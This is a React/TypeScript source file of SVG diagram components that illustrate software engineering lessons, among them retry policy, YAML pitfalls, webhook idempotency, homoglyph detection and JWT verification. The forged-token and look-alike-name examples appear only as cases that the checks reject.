        <text x={420} y={262} fill={color.muted} fontSize={19} fontFamily={sans}>
          shared machines · started on demand · reclaimed when idle · static pages served from the edge cache
        </text>
        <text x={0} y={340} fill={color.ink} fontSize={23} fontFamily={sans}>
          The catch
        </text>
        {[
          ["Cold starts", "when compute has to be created for a request"],
          ["Usage limits", "execution time, bandwidth, invocations: where the money is"],
          ["Less control", "over the machine your code runs on"],
        ].map(([t, d], i) => (
          <g key={t}>
            <text x={0} y={384 + i * 42} fill={color.warm} fontSize={22} fontFamily={sans}>
              {t}
            </text>
            <text x={220} y={384 + i * 42} fill={color.muted} fontSize={21} fontFamily={sans}>
              {d}
            </text>
          </g>
        ))}
      </svg>
    </Frame>
  );
}

/* 60. LLM retries ---------------------------------------------------------------------------------------------- */
export function FigRetries() {
  const rows: [string, boolean][] = [
    ["429 rate limit", true],
    ["500, 502, 503, 504", true],
    ["529 overloaded", true],
    ["408, timeouts, ECONNRESET", true],
    ["400, 422 bad request", false],
    ["401, 403 auth", false],
  ];
  return (
    <Frame kicker="Calling LLM APIs under load" title="Retry what can recover, back off with jitter, then fall back">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        {rows.map(([r, ok], i) => (
          <g key={r}>
            <text x={0} y={40 + i * 52} fill={ok ? color.accent : color.warm} fontSize={26} fontFamily={sans} fontWeight={700}>
              {ok ? "✓" : "✗"}
            </text>
            <text x={40} y={40 + i * 52} fill={color.ink} fontSize={22} fontFamily={mono}>
              {r}
            </text>
            <text x={440} y={40 + i * 52} fill={color.muted} fontSize={19} fontFamily={sans}>
              {ok ? "retry" : "never retry: fails the same way"}
            </text>
          </g>
        ))}
        <text x={800} y={40} fill={color.ink} fontSize={23} fontFamily={sans}>
          Full jitter: wait a random time in a window
        </text>
        <text x={800} y={70} fill={color.ink} fontSize={23} fontFamily={sans}>
          that doubles after each failure
        </text>
        {[1, 2, 4, 8].map((w, i) => (
          <g key={w}>
            <text x={800} y={128 + i * 52} fill={color.muted} fontSize={18} fontFamily={mono}>
              retry {i + 1}
            </text>
            <rect x={900} y={108 + i * 52} width={w * 66} height={30} rx={5} fill={color.accentDim} stroke={color.accent} />
          </g>
        ))}
        <text x={800} y={350} fill={color.muted} fontSize={19} fontFamily={sans}>
          A longer Retry-After wins over the computed wait.
        </text>
        <text x={0} y={420} fill={color.ink} fontSize={23} fontFamily={sans}>
          Retry budget runs out
        </text>
        <Arrow x1={260} y1={413} x2={330} y2={413} />
        <text x={344} y={420} fill={color.accent} fontSize={23} fontFamily={sans}>
          fall back to a tested alternative model, and log which one answered
        </text>
        <text x={0} y={490} fill={color.muted} fontSize={20} fontFamily={sans}>
          Jitter keeps thousands of clients from retrying at the same moment after an outage.
        </text>
      </svg>
    </Frame>
  );
}

/* 61. AI code detector ----------------------------------------------------------------------------------------- */
export function FigDetectorBug() {
  const data: [string, number, number][] = [
    ["Python", 48, 78],
    ["Java", 18, 18],
    ["JavaScript", 21, 21],
  ];
  return (
    <Frame kicker="Master the Interview · AI-written code detector review" title="Python and Java were scored with the JavaScript models">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        {["Python code", "Java code", "JavaScript code"].map((t, i) => (
          <g key={t}>
            <Box x={0} y={20 + i * 100} w={260} h={70} title={t} tone={i < 2 ? color.warm : color.ink} />
            <Arrow x1={260} y1={55 + i * 100} x2={460} y2={i < 2 ? 255 : 255} tone={i < 2 ? color.warm : color.faint} />
          </g>
        ))}
        <Box x={460} y={210} w={330} h={90} title="model/*.pkl = JavaScript" sub="last language in the training loop" tone={color.warm} />
        <text x={0} y={360} fill={color.muted} fontSize={20} fontFamily={sans}>
          A leftover save after the loop; the API loads those files. No error, confident output.
        </text>
        <text x={860} y={36} fill={color.ink} fontSize={23} fontFamily={sans}>
          Training files per language
        </text>
        {data.map(([lang, ai, human], i) => (
          <g key={lang}>
            <text x={860} y={96 + i * 80} fill={color.ink} fontSize={21} fontFamily={sans}>
              {lang}
            </text>
            <rect x={1010} y={76 + i * 80} width={ai * 4} height={26} rx={4} fill={color.warm} />
            <text x={1018 + ai * 4} y={96 + i * 80} fill={color.warm} fontSize={18} fontFamily={mono}>
              {ai} AI
            </text>
            <rect x={1010} y={106 + i * 80} width={human * 4} height={26} rx={4} fill={color.accent} />
            <text x={1018 + human * 4} y={126 + i * 80} fill={color.accent} fontSize={18} fontFamily={mono}>
              {human} human
            </text>
          </g>
        ))}
        <text x={860} y={360} fill={color.muted} fontSize={20} fontFamily={sans}>
          Too few for any accuracy figure to mean much.
        </text>
        <text x={0} y={470} fill={color.ink} fontSize={22} fontFamily={sans}>
          To trust a number: hundreds of files per language, test authors unseen in training,
        </text>
        <text x={0} y={506} fill={color.ink} fontSize={22} fontFamily={sans}>
          and per-language metrics with confidence intervals.
        </text>
      </svg>
    </Frame>
  );
}

/* 62. YAML colon in a run step ------------------------------------------------------------------------------- */
export function FigYamlColon() {
  const code = (y: number, lines: [string, string][], tone: string, label: string, verdict: string) => (
    <g>
      <text x={0} y={y} fill={tone} fontSize={22} fontFamily={sans}>
        {label}
      </text>
      <rect x={0} y={y + 14} width={1456} height={lines.length * 34 + 22} rx={10} fill={color.surface} stroke={tone} strokeWidth={2} />
      {lines.map(([t, c], i) => (
        <text key={i} x={20} y={y + 50 + i * 34} fill={c} fontSize={20} fontFamily={mono}>
          {t}
        </text>
      ))}
      <text x={1436} y={y} fill={tone} fontSize={20} fontFamily={sans} textAnchor="end">
        {verdict}
      </text>
    </g>
  );
  return (
    <Frame kicker="GitHub Actions workflow · ADIPEC backend PR #4" title="One “: ” inside a run line, and the schedule never ran">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        {code(
          20,
          [['run: curl -X POST -H "x-cron-secret: ${{ secrets.CRON_SECRET }}" "$URL/cron/nightly"', color.ink]],
          color.warm,
          "Broken: a plain scalar containing “: ”",
          "PyYAML, yaml (JS), Ruby: all reject the file"
        )}
        {code(
          140,
          [
            ["run: |", color.ink],
            ['\u00a0\u00a0curl -X POST -H "x-cron-secret: ${{ secrets.CRON_SECRET }}" "$URL/cron/nightly"', color.ink],
          ],
          color.accent,
          "Fixed: a block scalar (or quote the whole value)",
          "all three parse it"
        )}
        {code(
          300,
          [['run: echo "build" #42 done', color.ink]],
          color.warm,
          "Silent: “ #” starts a comment",
          'parses fine; the command is only  echo "build"'
        )}
        <text x={0} y={460} fill={color.ink} fontSize={23} fontFamily={sans}>
          GitHub rejected the whole file, so the nightly and weekly schedules simply never fired: no failed run to notice.
        </text>
        <text x={0} y={500} fill={color.muted} fontSize={21} fontFamily={sans}>
          The new CI check that parses every workflow had the same bug in its own one-line run (“aliases: true”) until it became a block scalar.
        </text>
      </svg>
    </Frame>
  );
}

/* 63. Redis wipe and requeue ------------------------------------------------------------------------------------ */
export function FigRedisRequeue() {
  const step = (x: number, n: string, t: string, sub: string, tone: string) => (
    <g>
      <rect x={x} y={20} width={330} height={160} rx={14} fill={color.surface} stroke={tone} strokeWidth={2} />
      <text x={x + 20} y={60} fill={color.muted} fontSize={18} fontFamily={mono}>
        {n}
      </text>
      <text x={x + 20} y={100} fill={tone} fontSize={25} fontFamily={sans}>
        {t}
      </text>
      <text x={x + 20} y={140} fill={color.muted} fontSize={19} fontFamily={sans}>
        {sub}
      </text>
    </g>
  );
  return (
    <Frame kicker="BullMQ on real Redis · database as the record · 20 companies" title="Redis forgot the queue; the database remembered the work">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        {step(0, "1", "20 jobs queued", "marked in_progress in the DB", color.ink)}
        {step(375, "2", "Redis restarts: 0 jobs", "DB still: 20 in progress", color.warm)}
        {step(750, "3", "Boot: requeue 20", "from the database, stable job IDs", color.accent)}
        {step(1125, "4", "20 done, each once", "max runs per company: 1", color.accent)}
        <text x={0} y={250} fill={color.ink} fontSize={23} fontFamily={sans}>
          Requeue twice (two boots, or a boot racing a retry)
        </text>
        <rect x={0} y={270} width={200} height={42} rx={6} fill={color.accent} />
        <text x={216} y={300} fill={color.ink} fontSize={21} fontFamily={mono}>
          jobId website-c1… : 10 runs
        </text>
        <rect x={0} y={326} width={400} height={42} rx={6} fill={color.warm} />
        <text x={416} y={356} fill={color.ink} fontSize={21} fontFamily={mono}>
          random IDs: 20 runs
        </text>
        <text x={0} y={440} fill={color.ink} fontSize={23} fontFamily={sans}>
          An idle worker still talks to Redis: 110 commands a minute, about 158,000 a day.
        </text>
        <text x={0} y={482} fill={color.muted} fontSize={21} fontFamily={sans}>
          BullMQ 5 rejects custom job IDs containing “:”, so website:c1 throws; use website-c1.
        </text>
      </svg>
    </Frame>
  );
}

/* 64. MX check ----------------------------------------------------------------------------------------------- */
export function FigMxCheck() {
  const rows: [string, string, string][] = [
    ["gmail.com", "MX found", "unknown"],
    ["example.com", "null MX (0 .)", "invalid"],
    ["neverssl.com", "no MX, has an A record", "unknown"],
    ["no-such-domain-…", "domain doesn't exist", "invalid"],
  ];
  const typos = ["gmial.com", "gamil.com", "gmai.com", "hotmial.com", "yaho.com", "outlok.com"];
  return (
    <Frame kicker="Email domain checks with DNS · live lookups" title="DNS can prove an address is bad, never that it's good">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        {rows.map(([d, r, v], i) => (
          <g key={d}>
            <text x={0} y={40 + i * 56} fill={color.ink} fontSize={22} fontFamily={mono}>
              {d}
            </text>
            <text x={300} y={40 + i * 56} fill={color.muted} fontSize={21} fontFamily={sans}>
              {r}
            </text>
            <text x={620} y={40 + i * 56} fill={v === "invalid" ? color.warm : color.accent} fontSize={22} fontFamily={mono}>
              {v}
            </text>
          </g>
        ))}
        <text x={0} y={280} fill={color.muted} fontSize={20} fontFamily={sans}>
          "unknown" means the domain can receive mail; the mailbox itself was never checked.
        </text>
        <rect x={800} y={0} width={656} height={300} rx={14} fill={color.surface} stroke={color.warm} strokeWidth={2} />
        <text x={824} y={40} fill={color.warm} fontSize={23} fontFamily={sans}>
          All six typo domains pass the DNS check
        </text>
        {typos.map((t, i) => (
          <text key={t} x={824 + (i % 2) * 310} y={90 + Math.floor(i / 2) * 44} fill={color.ink} fontSize={21} fontFamily={mono}>
            {t} → unknown
          </text>
        ))}
        <text x={824} y={256} fill={color.accent} fontSize={21} fontFamily={sans}>
          So suggest: “did you mean gmail.com?”
        </text>
        <text x={0} y={380} fill={color.ink} fontSize={23} fontFamily={sans}>
          An edit-distance check against big providers catches all six typos,
        </text>
        <text x={0} y={414} fill={color.ink} fontSize={23} fontFamily={sans}>
          but also suggests gmail.com for mail.com, a real provider: suggest, never auto-correct.
        </text>
      </svg>
    </Frame>
  );
}

/* 65. Duplicate companies ------------------------------------------------------------------------------------- */
export function FigDuplicateCompanies() {
  const rows: [string, string, string, boolean][] = [
    ["Siemens Energy L.L.C.", "SIEMENS ENERGY LLC", "1.00", true],
    ["Société Générale S.A.", "Societe Generale", "1.00", true],
    ["Al Masaood Oil & Gas", "… Oil and Gas Industry Supplies", "0.71", false],
    ["Gulf Valve Co.", "Gulf Valves Company", "0.33", false],
  ];
  return (
    <Frame kicker="Lead research pipeline · flag likely duplicates, never auto-merge" title="Duplicate keys: what they catch, and the Wix bug">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        <text x={0} y={30} fill={color.muted} fontSize={20} fontFamily={sans}>
          Name similarity (word overlap after normalising; flag at 0.75)
        </text>
        {rows.map(([a, b, sc, flag], i) => (
          <g key={a}>
            <text x={0} y={80 + i * 50} fill={color.ink} fontSize={21} fontFamily={sans}>
              {a}
            </text>
            <text x={320} y={80 + i * 50} fill={color.ink} fontSize={21} fontFamily={sans}>
              {b}
            </text>
            <text x={720} y={80 + i * 50} fill={flag ? color.accent : color.warm} fontSize={22} fontFamily={mono}>
              {sc} {flag ? "flag" : "miss"}
            </text>
          </g>
        ))}
        <text x={0} y={300} fill={color.muted} fontSize={19} fontFamily={sans}>
          Folding plurals catches valve/valves but matches Thomas to Thoma.
        </text>
        <rect x={900} y={0} width={556} height={330} rx={14} fill={color.surface} stroke={color.warm} strokeWidth={2} />
        <text x={924} y={40} fill={color.warm} fontSize={23} fontFamily={sans}>
          Domain key bug
        </text>
        <text x={924} y={84} fill={color.ink} fontSize={20} fontFamily={mono}>
          acme-valves.wixsite.com
        </text>
        <text x={924} y={116} fill={color.ink} fontSize={20} fontFamily={mono}>
          gulf-pumps.wixsite.com
        </text>
        <text x={924} y={156} fill={color.warm} fontSize={21} fontFamily={sans}>
          both → wixsite.com: "same domain"
        </text>
        <text x={924} y={206} fill={color.muted} fontSize={19} fontFamily={sans}>
          allowPrivateDomains: false ignores the
        </text>
        <text x={924} y={232} fill={color.muted} fontSize={19} fontFamily={sans}>
          public suffix list's private section
        </text>
        <text x={924} y={282} fill={color.accent} fontSize={21} fontFamily={sans}>
          true keeps each site separate
        </text>
        <text x={0} y={420} fill={color.ink} fontSize={23} fontFamily={sans}>
          Every flag carries a reason a reviewer can check, and "not a duplicate" is remembered for that pair.
        </text>
      </svg>
    </Frame>
  );
}

/* 66. Field locks --------------------------------------------------------------------------------------------- */
export function FigFieldLocks() {
  const fields: [string, string, string, boolean][] = [
    ["website.url", "https://gulf-valve.ae", "sara fixed it", true],
    ["website.summary", "Industrial valves since 1998.", "re-scraped", false],
    ["phone", "+971 4 111 1111", "re-scraped", false],
  ];
  return (
    <Frame kicker="People win over robots · edit history and field locks" title="A person's fix locks the field; re-scrapes skip it">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        {fields.map(([f, v, why, locked], i) => (
          <g key={f}>
            <rect
              x={0}
              y={i * 80}
              width={960}
              height={64}
              rx={10}
              fill={locked ? color.accentDim : color.surface}
              stroke={locked ? color.accent : color.line}
              strokeWidth={2}
            />
            <text x={20} y={i * 80 + 41} fill={color.muted} fontSize={20} fontFamily={mono}>
              {f}
            </text>
            <text x={260} y={i * 80 + 41} fill={color.ink} fontSize={21} fontFamily={sans}>
              {v}
            </text>
            <text x={940} y={i * 80 + 41} fill={locked ? color.accent : color.muted} fontSize={19} fontFamily={sans} textAnchor="end">
              {locked ? "🔒 " : ""}
              {why}
            </text>
          </g>
        ))}
        <rect x={1000} y={0} width={456} height={224} rx={12} fill={color.surface} stroke={color.line} />
        <text x={1020} y={36} fill={color.ink} fontSize={21} fontFamily={sans}>
          History, every change
        </text>
        <text x={1020} y={80} fill={color.muted} fontSize={18} fontFamily={mono}>
          phone, by system: 000 → 222
        </text>
        <text x={1020} y={116} fill={color.accent} fontSize={18} fontFamily={mono}>
          phone, by omar: 222 → 333 🔒
        </text>
        <text x={1020} y={152} fill={color.muted} fontSize={18} fontFamily={mono}>
          re-scrape with 444: skipped
        </text>
        <text x={1020} y={196} fill={color.muted} fontSize={17} fontFamily={sans}>
          2 history rows; the phone stays 333
        </text>
        <text x={0} y={320} fill={color.warm} fontSize={23} fontFamily={sans}>
          The gap: a scrape reads the locks, fetches pages for seconds, then writes.
        </text>
        <text x={0} y={356} fill={color.warm} fontSize={23} fontFamily={sans}>
          An edit made in between is overwritten. Check the lock inside the write itself.
        </text>
        <text x={0} y={430} fill={color.muted} fontSize={21} fontFamily={sans}>
          Same value saved again: no history row, no lock. Unlocking hands the field back to the robots.
        </text>
      </svg>
    </Frame>
  );
}

/* 67. Share generation ----------------------------------------------------------------------------------------- */
export function FigShareGeneration() {
  return (
    <Frame kicker="PlantDocket · revoking every guest link to a document · Go" title="Trash, then restore: do the old share links come back?">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        {["25 links issued (generation 0)", "Trash (generation → 1)", "Restore"].map((t, i) => (
          <g key={t}>
            <Box x={i * 420} y={20} w={360} h={90} title={t} tone={i === 1 ? color.warm : color.ink} />
            {i < 2 && <Arrow x1={i * 420 + 360} y1={65} x2={i * 420 + 420} y2={65} />}
          </g>
        ))}
        <rect x={0} y={170} width={700} height={160} rx={14} fill={color.surface} stroke={color.warm} strokeWidth={2} />
        <text x={24} y={212} fill={color.warm} fontSize={24} fontFamily={sans}>
          Check only "is it trashed?"
        </text>
        <text x={24} y={272} fill={color.ink} fontSize={44} fontFamily={mono}>
          25 of 25
        </text>
        <text x={24} y={310} fill={color.muted} fontSize={20} fontFamily={sans}>
          old links work again after restore
        </text>
        <rect x={756} y={170} width={700} height={160} rx={14} fill={color.accentDim} stroke={color.accent} strokeWidth={2} />
        <text x={780} y={212} fill={color.accent} fontSize={24} fontFamily={sans}>
          Link generation must equal the document's
        </text>
        <text x={780} y={272} fill={color.ink} fontSize={44} fontFamily={mono}>
          0 of 25
        </text>
        <text x={780} y={310} fill={color.muted} fontSize={20} fontFamily={sans}>
          new links issued after restore work
        </text>
        <text x={0} y={400} fill={color.ink} fontSize={23} fontFamily={sans}>
          One counter increment revokes every link at once, with no per-link writes.
        </text>
        <text x={0} y={440} fill={color.muted} fontSize={21} fontFamily={sans}>
          Checked on every request: a download resumed after trash and restore is refused on its next range.
        </text>
      </svg>
    </Frame>
  );
}

/* 68. dHash robustness ----------------------------------------------------------------------------------------- */
export function FigDhash() {
  const edits: [string, number][] = [
    ["Resized to 50%", 0],
    ["JPEG quality 40", 0],
    ["Brightness +20%", 2],
    ["Cropped 5% each side", 11],
    ["Rotated 3 degrees", 13],
  ];
  return (
    <Frame kicker="Perceptual hashing for reused ID photos · dHash, 64 bits" title="Hash the portrait, not the card: strangers sit further apart">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        <text x={0} y={24} fill={color.ink} fontSize={23} fontFamily={sans}>
          Same card, edited: bits different (of 64)
        </text>
        {edits.map(([name, bits], i) => (
          <g key={name}>
            <text x={0} y={84 + i * 58} fill={color.muted} fontSize={21} fontFamily={sans}>
              {name}
            </text>
            <rect x={280} y={62 + i * 58} width={Math.max(bits * 24, 4)} height={30} rx={6} fill={color.accent} />
            <text x={290 + Math.max(bits * 24, 4)} y={86 + i * 58} fill={color.ink} fontSize={21} fontFamily={mono}>
              {bits}
            </text>
          </g>
        ))}
        <rect x={760} y={0} width={696} height={340} rx={14} fill={color.surface} stroke={color.line} />
        <text x={784} y={40} fill={color.ink} fontSize={23} fontFamily={sans}>
          Closest different person (bits)
        </text>
        {[
          ["Whole card", 15, 23, color.warm],
          ["Portrait only", 23, 33, color.accent],
        ].map(([name, closest, median, tone], i) => (
          <g key={name as string}>
            <text x={784} y={104 + i * 110} fill={tone as string} fontSize={22} fontFamily={sans}>
              {name}
            </text>
            <rect x={784} y={120 + i * 110} width={(closest as number) * 18} height={30} rx={6} fill={tone as string} />
            <text x={796 + (closest as number) * 18} y={144 + i * 110} fill={color.ink} fontSize={21} fontFamily={mono}>
              {closest} (median {median})
            </text>
          </g>
        ))}
        <text x={784} y={318} fill={color.muted} fontSize={18} fontFamily={sans}>
          Every card of a type shares a layout, which pulls whole-card hashes together.
        </text>
        <text x={0} y={420} fill={color.ink} fontSize={23} fontFamily={sans}>
          Resizing and recompression change nothing; crops and rotation need a looser threshold.
        </text>
        <text x={0} y={460} fill={color.muted} fontSize={21} fontFamily={sans}>
          A match is a signal for review, never an automatic rejection. A file hash like SHA-256 misses these edits.
        </text>
      </svg>
    </Frame>
  );
}

/* 69. Agent evals ---------------------------------------------------------------------------------------------- */
export function FigAgentEvals() {
  return (
    <Frame kicker="Evaluating AI agents · outcomes first, then the trajectory" title="A demo proves nothing; a pass rate over repeated runs does">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        {[
          ["Task set", "realistic tasks"],
          ["Run each 3 to 5 times", "agents are non-deterministic"],
          ["Score outcomes in code", "is the end state right?"],
          ["Check the trajectory", "how it got there"],
        ].map(([t, s], i) => (
          <g key={t}>
            <Box x={i * 372} y={10} w={330} h={100} title={t} sub={s} tone={i === 2 ? color.accent : color.ink} />
            {i < 3 && <Arrow x1={i * 372 + 330} y1={60} x2={i * 372 + 372} y2={60} />}
          </g>
        ))}
        <rect x={0} y={160} width={600} height={190} rx={14} fill={color.surface} stroke={color.warm} strokeWidth={2} />
        <text x={24} y={200} fill={color.warm} fontSize={23} fontFamily={sans}>
          One task, five runs, 60% pass rate
        </text>
        {[1, 1, 0, 1, 0].map((ok, i) => (
          <g key={i}>
            <rect
              x={24 + i * 110}
              y={226}
              width={90}
              height={60}
              rx={10}
              fill={ok ? color.accentDim : color.surface}
              stroke={ok ? color.accent : color.warm}
              strokeWidth={2}
            />
            <text x={69 + i * 110} y={266} fill={ok ? color.accent : color.warm} fontSize={24} fontFamily={sans} textAnchor="middle">
              {ok ? "pass" : "fail"}
            </text>
          </g>
        ))}
        <text x={24} y={326} fill={color.muted} fontSize={19} fontFamily={sans}>
          Not "mostly working": it fails two times in five.
        </text>
        <rect x={640} y={160} width={816} height={190} rx={14} fill={color.surface} stroke={color.line} />
        <text x={664} y={200} fill={color.ink} fontSize={23} fontFamily={sans}>
          Trajectory metrics
        </text>
        {[
          ["Tool-call accuracy", "Steps per task"],
          ["Tokens and cost", "Latency p50 and p95"],
          ["Policy violations", "Recovery from tool errors"],
        ].map(([a, b], i) => (
          <g key={a}>
            <text x={664} y={244 + i * 36} fill={color.muted} fontSize={20} fontFamily={sans}>
              · {a}
            </text>
            <text x={1060} y={244 + i * 36} fill={color.muted} fontSize={20} fontFamily={sans}>
              · {b}
            </text>
          </g>
        ))}
        <text x={0} y={430} fill={color.ink} fontSize={23} fontFamily={sans}>
          Report the pass rate and consistency: the share of tasks that passed every run.
        </text>
        <text x={0} y={470} fill={color.muted} fontSize={21} fontFamily={sans}>
          Flaky tasks usually point to a vague tool description or an ambiguous error.
        </text>
      </svg>
    </Frame>
  );
}

/* 70. LiteLLM re-compression ----------------------------------------------------------------------------------- */
export function FigLitellmFix() {
  return (
    <Frame kicker="LiteLLM PR #38591 · merged · client-side tool loops" title="Retrieved content was compressed again, so the agent looped">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        <Box x={0} y={20} w={270} h={100} title="Long context" sub="large content" />
        <Arrow x1={270} y1={70} x2={390} y2={70} label="compress" />
        <Box x={390} y={20} w={270} h={100} title="Compact reference" sub="sent to the model" />
        <Arrow x1={660} y1={70} x2={780} y2={70} label="retrieve" />
        <Box x={780} y={20} w={280} h={100} title="Full content" sub="what the agent asked for" tone={color.accent} />
        <path d="M 920 120 C 920 230, 525 230, 525 128" fill="none" stroke={color.warm} strokeWidth={2.5} strokeDasharray="8 6" />
        <polygon points="525,122 517,138 533,138" fill={color.warm} />
        <text x={722} y={232} fill={color.warm} fontSize={20} fontFamily={sans} textAnchor="middle">
          bug: compressed again into the same reference
        </text>
        <rect x={1110} y={20} width={346} height={200} rx={14} fill={color.accentDim} stroke={color.accent} strokeWidth={2} />
        <text x={1134} y={60} fill={color.accent} fontSize={22} fontFamily={sans}>
          The fix
        </text>
        <text x={1134} y={100} fill={color.ink} fontSize={19} fontFamily={sans}>
          Don't re-compress content
        </text>
        <text x={1134} y={128} fill={color.ink} fontSize={19} fontFamily={sans}>
          that was just retrieved
        </text>
        <text x={1134} y={170} fill={color.muted} fontSize={18} fontFamily={sans}>
          One bug, one fix, one test
        </text>
        <text x={0} y={320} fill={color.ink} fontSize={23} fontFamily={sans}>
          The agent never saw what it asked for: it asked again, or answered from an empty skeleton.
        </text>
        <text x={0} y={380} fill={color.muted} fontSize={21} fontFamily={sans}>
          Getting it merged: start from your own friction · reproduce locally · keep it small ·
        </text>
        <text x={0} y={412} fill={color.muted} fontSize={21} fontFamily={sans}>
          explain the failure · add the test that would have caught it · let CI review your habits.
        </text>
      </svg>
    </Frame>
  );
}

/* 71. Homoglyphs ----------------------------------------------------------------------------------------------- */
export function FigHomoglyph() {
  const rows: [string, string, string][] = [
    ["pаypal", "Cyrillic а (U+0430)", "mixed scripts · looks like paypal"],
    ["ＰａｙＰａｌ", "fullwidth letters", "NFKC folds it · looks like paypal"],
    ["ali​ahmed", "zero-width space", "invisible character · looks like aliahmed"],
    ["Александр", "all Cyrillic", "allowed: a normal Russian name"],
    ["مُحَمَّد", "Arabic with vowel marks", "allowed: marks are Mn, not Cf"],
  ];
  return (
    <Frame kicker="Homoglyph names · Python, unicodedata" title="Same look, different letters: what each check catches">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        {rows.map(([name, trick, verdict], i) => {
          const ok = i > 2;
          return (
            <g key={trick}>
              <rect
                x={0}
                y={i * 72}
                width={1456}
                height={58}
                rx={10}
                fill={ok ? color.accentDim : color.surface}
                stroke={ok ? color.accent : color.warm}
                strokeWidth={2}
              />
              <text x={24} y={i * 72 + 38} fill={color.ink} fontSize={26} fontFamily={sans}>
                {i === 2 ? "ali⟨ZWSP⟩ahmed" : name}
              </text>
              <text x={360} y={i * 72 + 37} fill={color.muted} fontSize={20} fontFamily={sans}>
                {trick}
              </text>
              <text x={1432} y={i * 72 + 37} fill={ok ? color.accent : color.warm} fontSize={20} fontFamily={sans} textAnchor="end">
                {verdict}
              </text>
            </g>
          );
        })}
        {[
          ["NFKC", "fullwidth → plain"],
          ["Mixed script per word", "Latin + Cyrillic"],
          ["Skeleton collision", "maps look-alikes"],
          ["Format characters", "category Cf"],
        ].map(([t, s], i) => (
          <Box key={t} x={i * 372} y={400} w={340} h={90} title={t} sub={s} />
        ))}
      </svg>
    </Frame>
  );
}

/* 72. Idempotent webhooks -------------------------------------------------------------------------------------- */
export function FigIdempotentWebhook() {
  return (
    <Frame kicker="Idempotent webhooks · Node.js, node:sqlite" title="Claim the event ID first; release it if the work fails">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        <Box x={0} y={20} w={260} h={100} title="Webhook" sub="delivered at least once" />
        <Arrow x1={260} y1={70} x2={340} y2={70} />
        <Box x={340} y={20} w={300} h={100} title="Claim event ID" sub="unique constraint" tone={color.accent} />
        <Arrow x1={640} y1={70} x2={720} y2={70} label="new" />
        <Box x={720} y={20} w={260} h={100} title="Do the work" sub="send email, charge" />
        <Arrow x1={980} y1={70} x2={1060} y2={70} label="ok" />
        <Box x={1060} y={20} w={396} h={100} title="Mark done → 200" />
        <Arrow x1={850} y1={120} x2={850} y2={200} />
        <text x={864} y={168} fill={color.muted} fontSize={18} fontFamily={sans}>
          throws
        </text>
        <Box x={700} y={200} w={300} h={90} title="Release claim → 500" sub="the retry can run it" tone={color.warm} />
        <Arrow x1={490} y1={120} x2={490} y2={200} />
        <text x={504} y={168} fill={color.muted} fontSize={18} fontFamily={sans}>
          already claimed
        </text>
        <Box x={340} y={200} w={300} h={90} title="Skip → 200" sub="no second email" />
        <Box x={1060} y={200} w={396} h={90} title="Stale claim (> 5 min)" sub="a crashed worker's: take it over" />
        <rect x={0} y={340} width={1456} height={130} rx={14} fill={color.surface} stroke={color.line} />
        <text x={24} y={382} fill={color.ink} fontSize={22} fontFamily={mono}>
          evt_1 delivered twice → 200, 200 → 1 email
        </text>
        <text x={24} y={422} fill={color.ink} fontSize={22} fontFamily={mono}>
          evt_2 "SMTP timeout" → 500, retry → 200 → 2 attempts
        </text>
        <text x={24} y={456} fill={color.muted} fontSize={18} fontFamily={sans}>
          One gap: a crash after sending but before "done" resends after 5 minutes. Pass an idempotency key downstream.
        </text>
      </svg>
    </Frame>
  );
}

/* 73. JWT verification ----------------------------------------------------------------------------------------- */
export function FigJwtChecks() {
  const tests: [string, string][] = [
    ['alg "none", signature dropped', "unexpected alg none"],
    ['payload edited to "sub": "admin"', "bad signature"],
    ["valid token for billing-api", "wrong audience"],
    ["exp 31 s ago (skew 30 s)", "expired"],
  ];
  return (
    <Frame kicker="JWT verification · node:crypto, HS256 · use jose in production" title="Decoding a JWT proves nothing; verifying it does">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        {[
          ["Split", "header.payload.signature"],
          ["Your algorithm", "ignore the token's alg"],
          ["Signature", "timing-safe compare"],
          ["Claims", "exp, iss, aud"],
        ].map(([t, s], i) => (
          <g key={t}>
            <Box x={i * 372} y={10} w={330} h={100} title={t} sub={s} tone={i === 1 ? color.accent : color.ink} />
            {i < 3 && <Arrow x1={i * 372 + 330} y1={60} x2={i * 372 + 372} y2={60} />}
          </g>
        ))}
        <text x={0} y={180} fill={color.ink} fontSize={23} fontFamily={sans}>
          Attacks, as tests: each one is rejected
        </text>
        {tests.map(([attack, err], i) => (
          <g key={err}>
            <rect x={0} y={200 + i * 62} width={1456} height={50} rx={10} fill={color.surface} stroke={color.line} />
            <text x={24} y={233 + i * 62} fill={color.muted} fontSize={21} fontFamily={sans}>
              {attack}
            </text>
            <text x={1432} y={233 + i * 62} fill={color.warm} fontSize={21} fontFamily={mono} textAnchor="end">
              throws: {err}
            </text>
          </g>
        ))}
        <text x={0} y={480} fill={color.accent} fontSize={22} fontFamily={sans}>
          exp 29 s ago passes: inside the 30 s clock skew allowance.
        </text>
      </svg>
    </Frame>
  );
}

/* 74. Kanban orphans ------------------------------------------------------------------------------------------- */
export function FigKanbanOrphans() {
  const cols: [string, string[]][] = [
    ["Replied", ["#4"]],
    ["Positive Intent", []],
    ["Meeting Booked", ["#5"]],
    ["Nurturing", []],
  ];
  return (
    <Frame kicker="CRM board · one column per status" title="A status without a column hides its records, with no error">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        <rect x={0} y={0} width={360} height={270} rx={14} fill={color.surface} stroke={color.warm} strokeWidth={2} />
        <text x={20} y={36} fill={color.warm} fontSize={21} fontFamily={sans}>
          No column after the refactor
        </text>
        {["#1 New", "#2 New", "#3 Contacted"].map((t, i) => (
          <g key={t}>
            <rect x={20} y={56 + i * 54} width={320} height={42} rx={8} fill="none" stroke={color.warm} strokeDasharray="6 5" />
            <text x={36} y={84 + i * 54} fill={color.muted} fontSize={19} fontFamily={mono}>
              {t}: not drawn
            </text>
          </g>
        ))}
        <text x={20} y={240} fill={color.muted} fontSize={17} fontFamily={sans}>
          #6 Converted: hidden on purpose
        </text>
        {cols.map(([name, items], i) => (
          <g key={name}>
